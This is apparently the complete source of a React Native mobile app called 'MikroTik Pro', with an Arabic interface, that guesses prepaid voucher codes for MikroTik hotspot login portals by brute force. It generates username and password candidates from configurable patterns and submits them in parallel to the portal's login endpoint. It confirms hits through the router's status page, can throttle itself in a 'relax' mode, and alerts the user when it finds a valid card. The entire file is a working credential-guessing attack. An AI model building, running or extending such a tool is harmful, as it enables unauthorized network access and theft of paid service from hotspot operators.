import React, { useState, useRef, useEffect } from 'react';
import { SafeAreaView, Text, View, StyleSheet, TextInput, TouchableOpacity, ScrollView, Alert, Linking, Switch } from 'react-native';
import AsyncStorage from '@react-native-async-storage/async-storage';
import Slider from '@react-native-community/slider';
import BackgroundTimer from 'react-native-background-timer';
import { Notifications } from 'react-native-notifications';

const STATUS_PATH = "/status?var=callBack";
const FRESH_UPTIME_SECONDS = 15;

export default function App() {
  // إعدادات الشبكة
  const [url, setUrl] = useState('http://192.168.1.1/login');
  const [networkName, setNetworkName] = useState('my_network');
  
  // إعدادات نمط الكرت (من الكود البسيط)
  const [networkType, setNetworkType] = useState('1'); // 1: يوزر، 2: يوزر+باس مخفي، 3: يوزر+باس
  const [charSet, setCharSet] = useState('1'); // 1: أرقام، 2: حروف، 3: الاثنين
  const [length, setLength] = useState('4');
  const [prefix, setPrefix] = useState('');
  const [suffix, setSuffix] = useState('');
  const [allowedDigits, setAllowedDigits] = useState(''); // مثال: 12345
  const [passLength, setPassLength] = useState('4');
  const [passPrefix, setPassPrefix] = useState('');
  const [passSuffix, setPassSuffix] = useState('');
  const [passCharSet, setPassCharSet] = useState('1');
  
  const [attempts, setAttempts] = useState('1000');
  const [keyword, setKeyword] = useState('status');
  
  // إعدادات الأداء
  const [parallel, setParallel] = useState(10);
  const [waitDelay, setWaitDelay] = useState(0.5);
  const [isRelaxMode, setIsRelaxMode] = useState(false);
  
  // الحالة
  const [logs, setLogs] = useState('التطبيق جاهز...');
  const [isRunning, setIsRunning] = useState(false);
  const [isPaused, setIsPaused] = useState(false);
  const [foundCards, setFoundCards] = useState([]);
  const [last8, setLast8] = useState([]);
  const [progress, setProgress] = useState(0);
  const [showDevTools, setShowDevTools] = useState(false);

  const stopRef = useRef(false);
  const pauseRef = useRef(false);
  const historyRef = useRef(new Set());
  const totalAttemptsRef = useRef(0);

  useEffect(() => {
    loadHistory();
    Notifications.registerRemoteNotifications();
  }, []);

  const loadHistory = async () => {
    try {
      const saved = await AsyncStorage.getItem(`history_${networkName}`);
      if (saved) historyRef.current = new Set(JSON.parse(saved));
    } catch (e) {}
  };

  const saveHistory = async () => {
    try {
      await AsyncStorage.setItem(`history_${networkName}`, JSON.stringify(Array.from(historyRef.current)));
    } catch (e) {}
  };

  const getChars = (type, allowed) => {
    if (allowed && allowed.trim() !== '') return allowed.trim();
    if (type === '1') return "0123456789";
    if (type === '2') return "abcdefghijklmnopqrstuvwxyz";
    return "1234567890abcdefghijklmnopqrstuvwxyz";
  };

  const generateString = (chars, len) => {
    if (chars === "0123456789") {
      const max = Math.pow(10, len) - 1;
      const num = Math.floor(Math.random() * (max + 1));
      return String(num).padStart(len, '0');
    } else {
      let res = "";
      let c = chars;
      while (c.length < len) c += chars;
      for (let i = 0; i < len; i++) res += c.charAt(Math.floor(Math.random() * c.length));
      return res;
    }
  };

  const generateVoucher = () => {
    for (let attempt = 0; attempt < 100; attempt++) {
      const uLen = (parseInt(length) || 4) - (prefix.length + suffix.length);
      const uChars = getChars(charSet, allowedDigits);
      const userBody = generateString(uChars, uLen > 0 ? uLen : 1);
      const username = prefix + userBody + suffix;

      let password = "";
      if (networkType === '2') {
        password = username;
      } else if (networkType === '3') {
        const pLen = (parseInt(passLength) || 4) - (passPrefix.length + passSuffix.length);
        const pChars = getChars(passCharSet, '');
        const passBody = generateString(pChars, pLen > 0 ? pLen : 1);
        password = passPrefix + passBody + passSuffix;
      }

      const key = `${username}|${password}`;
      if (!historyRef.current.has(key)) {
        historyRef.current.add(key);
        if (historyRef.current.size % 10 === 0) saveHistory();
        return { username, password, key };
      }
    }
    return null;
  };

  const parseUptime = (s) => {
    if (!s) return -1;
    const m = s.match(/^(?:(\d+)d)?(?:(\d+)h)?(?:(\d+)m)?(?:(\d+)s)?$/);
    if (!m) return -1;
    return (parseInt(m[1]||0) * 86400) + (parseInt(m[2]||0) * 3600) + (parseInt(m[3]||0) * 60) + parseInt(m[4]||0);
  };

  const getStatus = async (baseUrl) => {
    try {
      const res = await fetch(baseUrl + STATUS_PATH, {
        headers: { 'Accept': 'application/json', 'X-Requested-With': 'XMLHttpRequest' }
      });
      const text = await res.text();
      const s = text.indexOf('{'), e = text.lastIndexOf('}');
      if (s !== -1 && e > s) return JSON.parse(text.substring(s, e + 1));
      return null;
    } catch { return null; }
  };

  const checkVoucher = async (voucher, baseUrl) => {
    const { username, password } = voucher;

    // فحص حالة الشبكة قبل المحاولة
    const before = await getStatus(baseUrl);
    const beforeActive = before && (before.logged_in === true || before.logged_in === 'true' || before.logged_in === '1');
    const beforeUptime = before ? parseUptime(String(before.uptime || '').trim()) : -1;

    try {
      const body = `username=${encodeURIComponent(username)}&password=${encodeURIComponent(password)}&dst=${encodeURIComponent(baseUrl + '/')}`;
      const res = await fetch(baseUrl + '/login', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: body
      });
      
      const resText = await res.text();
      if (keyword && resText.includes(keyword)) return { success: true, status: { username } };
      
    } catch (e) {}

    // فحص uptime (V14)
    const checks = [0, 150, 400];
    for (let i = 0; i < checks.length; i++) {
      if (i > 0) await new Promise(r => setTimeout(r, checks[i] - checks[i-1]));
      const st = await getStatus(baseUrl);
      if (!st) continue;

      const u = String(st.username || '').trim();
      const nowActive = st.logged_in === true || st.logged_in === 'true' || st.logged_in === '1';
      const nowUptime = parseUptime(String(st.uptime || '').trim());

      if (u && u === username) return { success: true, status: st };
      if (nowActive && beforeUptime > 30 && nowUptime >= 0 && nowUptime <= FRESH_UPTIME_SECONDS) return { success: true, status: st };
      if (nowActive && !beforeActive && nowUptime >= 0 && nowUptime <= FRESH_UPTIME_SECONDS) return { success: true, status: st };
    }

    return { success: false, status: null };
  };

  const handleVerify = async () => {
    setLogs("⏳ جاري التحقق من الشبكة...");
    const gateways = ['192.168.1.1', '192.168.0.1', '10.0.0.1', '192.168.8.1', '192.168.43.1'];
    let detected = null;
    for (let ip of gateways) {
      try {
        const res = await fetch(`http://${ip}/status?var=callBack`, { method: 'HEAD' });
        if (res.status === 200 || res.status === 401 || res.status === 302) {
          detected = `http://${ip}/login`;
          break;
        }
      } catch (e) {}
    }
    if (detected) {
      setUrl(detected);
      setLogs(`✅ تم اكتشاف الشبكة والرابط: ${detected}`);
    } else {
      setLogs(`⚠️ لم يتم اكتشاف الشبكة تلقائياً. تأكد من اتصالك أو أدخل الرابط يدوياً.`);
    }
  };

  const startEngine = async () => {
    if (isRunning) return;
    setIsRunning(true);
    setIsPaused(false);
    setFoundCards([]);
    stopRef.current = false;
    pauseRef.current = false;

    const baseUrl = url.trim().startsWith('http') ? url.trim() : 'http://' + url.trim();
    const count = parseInt(attempts) || 100;
    const par = parseInt(parallel) || 10;
    const delayMs = (parseFloat(waitDelay) || 0.5) * 1000;

    setLogs(`🚀 بدء المحرك بنجاح...\nعدد العمال: ${par}\nالانتظار: ${waitDelay}s`);

    // تشغيل المؤقت في الخلفية
    BackgroundTimer.runBackgroundTimer(() => {}, 1000);

    const worker = async (id) => {
      while (!stopRef.current) {
        if (pauseRef.current) { await new Promise(r => setTimeout(r, 200)); continue; }
        if (totalAttemptsRef.current >= count) break;

        const voucher = generateVoucher();
        if (!voucher) { setLogs('تم استنفاد كل الاحتمالات!'); break; }

        totalAttemptsRef.current++;
        const currentNum = totalAttemptsRef.current;

        setProgress(Math.round((currentNum / count) * 100));
        setLast8(prev => [{ u: voucher.username, p: voucher.password }, ...prev].slice(0, 8));

        const res = await checkVoucher(voucher, baseUrl);

        if (res.success) {
          setFoundCards(prev => [...prev, voucher.username]);
          setLogs(prev => `🎉 الكرت الصحيح: ${voucher.username}\n` + prev);
          Notifications.postLocalNotification({
            title: "تم العثور على كرت!",
            body: `الكرت: ${voucher.username}`,
            sound: "default"
          });
          stopRef.current = true;
          break;
        }

        // وضع الاسترخاء (3 ثوان كل 50 محاولة)
        if (isRelaxMode && currentNum % 50 === 0) {
          await new Promise(r => setTimeout(r, 3000));
        }

        await new Promise(r => setTimeout(r, delayMs));
      }
    };

    const workers = [];
    for (let i = 0; i < par; i++) workers.push(worker(i));
    await Promise.all(workers);

    BackgroundTimer.stopBackgroundTimer();
    setIsRunning(false);
    setLogs(prev => `⏹ توقف المحرك. الإجمالي: ${totalAttemptsRef.current}\n` + prev);
    saveHistory();
  };

  const handleStop = () => {
    stopRef.current = true;
    setIsRunning(false);
  };

  const togglePause = () => {
    setIsPaused(!isPaused);
    pauseRef.current = !isPaused;
  };

  const handleOpenLogin = () => {
    Linking.openURL(url);
  };

  return (
    <SafeAreaView style={styles.container}>
      <ScrollView contentContainerStyle={styles.scroll}>
        <Text style={styles.headerTitle}>MikroTik Pro</Text>
        <Text style={styles.headerSub}>النسخة الشاملة (V14 + UI)</Text>

        {/* 1. الشبكة */}
        <View style={styles.card}>
          <Text style={styles.cardTitle}>① إعدادات الشبكة</Text>
          <TextInput style={styles.input} value={url} onChangeText={setUrl} placeholder="رابط الدخول" />
          <View style={styles.row}>
            <TouchableOpacity style={styles.btnVerify} onPress={handleVerify}><Text style={styles.btnText}>🔍 تحقق</Text></TouchableOpacity>
            <TouchableOpacity style={styles.btnLogin} onPress={handleOpenLogin}><Text style={styles.btnText}>🌐 دخول للصفحة</Text></TouchableOpacity>
          </View>
          <TextInput style={styles.input} value={networkName} onChangeText={setNetworkName} placeholder="اسم الشبكة (لحفظ المحاولات)" />
        </View>

        {/* 2. نمط الكرت */}
        <View style={styles.card}>
          <Text style={styles.cardTitle}>② نمط الكرت (User)</Text>
          <View style={styles.row}>
            <TouchableOpacity style={[styles.btnSmall, charSet==='1' && styles.btnActive]} onPress={() => setCharSet('1')}><Text style={styles.btnText}>أرقام</Text></TouchableOpacity>
            <TouchableOpacity style={[styles.btnSmall, charSet==='2' && styles.btnActive]} onPress={() => setCharSet('2')}><Text style={styles.btnText}>حروف</Text></TouchableOpacity>
            <TouchableOpacity style={[styles.btnSmall, charSet==='3' && styles.btnActive]} onPress={() => setCharSet('3')}><Text style={styles.btnText}>الاثنين</Text></TouchableOpacity>
          </View>
          <TextInput style={styles.input} value={length} onChangeText={setLength} placeholder="الطول" keyboardType="numeric" />
          <TextInput style={styles.input} value={prefix} onChangeText={setPrefix} placeholder="البداية الثابتة" />
          <TextInput style={styles.input} value={suffix} onChangeText={setSuffix} placeholder="النهاية الثابتة" />
          <TextInput style={styles.input} value={allowedDigits} onChangeText={setAllowedDigits} placeholder="الأرقام المسموحة (مثال: 12345)" />
        </View>

        {/* 3. الأداء */}
        <View style={styles.card}>
          <Text style={styles.cardTitle}>③ التحكم في الأداء</Text>
          <Text style={styles.sliderLabel}>التوازي: {parallel}</Text>
          <Slider style={styles.slider} minimumValue={1} maximumValue={20} step={1} value={parallel} onValueChange={setParallel} />
          <Text style={styles.sliderLabel}>الانتظار: {waitDelay.toFixed(1)}s</Text>
          <Slider style={styles.slider} minimumValue={0.1} maximumValue={2.0} step={0.1} value={waitDelay} onValueChange={setWaitDelay} />
          <TextInput style={styles.input} value={attempts} onChangeText={setAttempts} placeholder="عدد المحاولات" keyboardType="numeric" />
          <TextInput style={styles.input} value={keyword} onChangeText={setKeyword} placeholder="الكلمة المفتاحية" />
          <View style={styles.row}>
            <Text style={styles.switchText}>وضع الاسترخاء (3s كل 50)</Text>
            <Switch value={isRelaxMode} onValueChange={setIsRelaxMode} />
          </View>
        </View>

        {/* أزرار التحكم */}
        <View style={styles.row}>
          <TouchableOpacity style={[styles.btn, styles.btnStart]} onPress={startEngine} disabled={isRunning}><Text style={styles.btnText}>▶ ابدأ</Text></TouchableOpacity>
          <TouchableOpacity style={[styles.btn, styles.btnPause]} onPress={togglePause} disabled={!isRunning}><Text style={styles.btnText}>{isPaused ? '▶ استئناف' : '⏸ إيقاف مؤقت'}</Text></TouchableOpacity>
          <TouchableOpacity style={[styles.btn, styles.btnStop]} onPress={handleStop} disabled={!isRunning}><Text style={styles.btnText}>⏹ إنهاء</Text></TouchableOpacity>
        </View>

        <View style={styles.progressBg}><View style={[styles.progressFill, {width: `${progress}%`}]} /></View>

        {/* الكروت الناجحة */}
        {foundCards.length > 0 && (
          <View style={styles.greenCard}>
            <Text style={styles.greenText}>🎫 الكروت الناجحة:</Text>
            {foundCards.map((c, i) => <Text key={i} style={styles.greenText}>{c}</Text>)}
          </View>
        )}

        {/* آخر 8 محاولات */}
        <View style={styles.card}>
          <Text style={styles.cardTitle}>⏱ آخر 8 محاولات</Text>
          {last8.map((item, i) => <Text key={i} style={styles.logText}>{item.u} | {item.p || 'لا يوجد باس'}</Text>)}
        </View>

        {/* السجل وأدوات المطور */}
        <TouchableOpacity style={styles.btnDev} onPress={() => setShowDevTools(!showDevTools)}><Text style={styles.btnText}>🛠 أدوات المطور</Text></TouchableOpacity>
        {showDevTools && <View style={styles.cardLog}><Text style={styles.logText}>المحاولات المخزنة: {historyRef.current.size}</Text></View>}

        <View style={styles.cardLog}>
          <Text style={styles.cardTitle}>📋 السجل</Text>
          <Text style={styles.logText}>{logs}</Text>
        </View>
      </ScrollView>
    </SafeAreaView>
  );
}

const styles = StyleSheet.create({
  container: { flex: 1, backgroundColor: '#0B0F19' },
  scroll: { padding: 15 },
  headerTitle: { fontSize: 26, fontWeight: 'bold', color: '#00E5FF', textAlign: 'center', marginTop: 10 },
  headerSub: { fontSize: 14, color: '#8892B0', textAlign: 'center', marginBottom: 20 },
  card: { backgroundColor: '#151C2C', padding: 15, borderRadius: 12, marginBottom: 15, borderWidth: 1, borderColor: '#233148' },
  cardTitle: { color: '#00E5FF', fontSize: 15, marginBottom: 10, fontWeight: 'bold' },
  input: { backgroundColor: '#0B0F19', color: '#FFF', padding: 10, borderRadius: 8, marginBottom: 10, borderWidth: 1, borderColor: '#233148' },
  row: { flexDirection: 'row', justifyContent: 'space-between', marginBottom: 10, flexWrap: 'wrap' },
  btnSmall: { backgroundColor: '#233148', padding: 10, borderRadius: 8, flex: 1, marginHorizontal: 2, alignItems: 'center' },
  btnActive: { backgroundColor: '#00E5FF' },
  btnVerify: { backgroundColor: '#00E5FF', padding: 12, borderRadius: 8, flex: 1, marginRight: 5, alignItems: 'center' },
  btnLogin: { backgroundColor: '#233148', padding: 12, borderRadius: 8, flex: 1, marginLeft: 5, alignItems: 'center' },
  btn: { padding: 15, borderRadius: 8, alignItems: 'center', flex: 1, marginHorizontal: 2 },
  btnStart: { backgroundColor: '#00E676' },
  btnPause: { backgroundColor: '#FFC107' },
  btnStop: { backgroundColor: '#FF1744' },
  btnText: { color: '#000', fontWeight: 'bold', fontSize: 12 },
  sliderLabel: { color: '#8892B0', marginBottom: 5 },
  slider: { width: '100%', height: 40 },
  switchText: { color: '#FFF', fontSize: 14 },
  progressBg: { height: 10, backgroundColor: '#233148', borderRadius: 5, marginVertical: 15, overflow: 'hidden' },
  progressFill: { height: '100%', backgroundColor: '#00E5FF' },
  greenCard: { backgroundColor: '#00E676', padding: 20, borderRadius: 12, marginBottom: 15 },
  greenText: { color: '#000', fontWeight: 'bold', fontSize: 16, marginBottom: 5 },
  cardLog: { backgroundColor: '#0B0F19', padding: 15, borderRadius: 12, marginBottom: 15, borderWidth: 1, borderColor: '#233148', minHeight: 80 },
  logText: { color: '#64FFDA', fontFamily: 'monospace', marginTop: 5, fontSize: 13 },
  btnDev: { backgroundColor: '#233148', padding: 12, borderRadius: 8, alignItems: 'center', marginBottom: 15 },
});
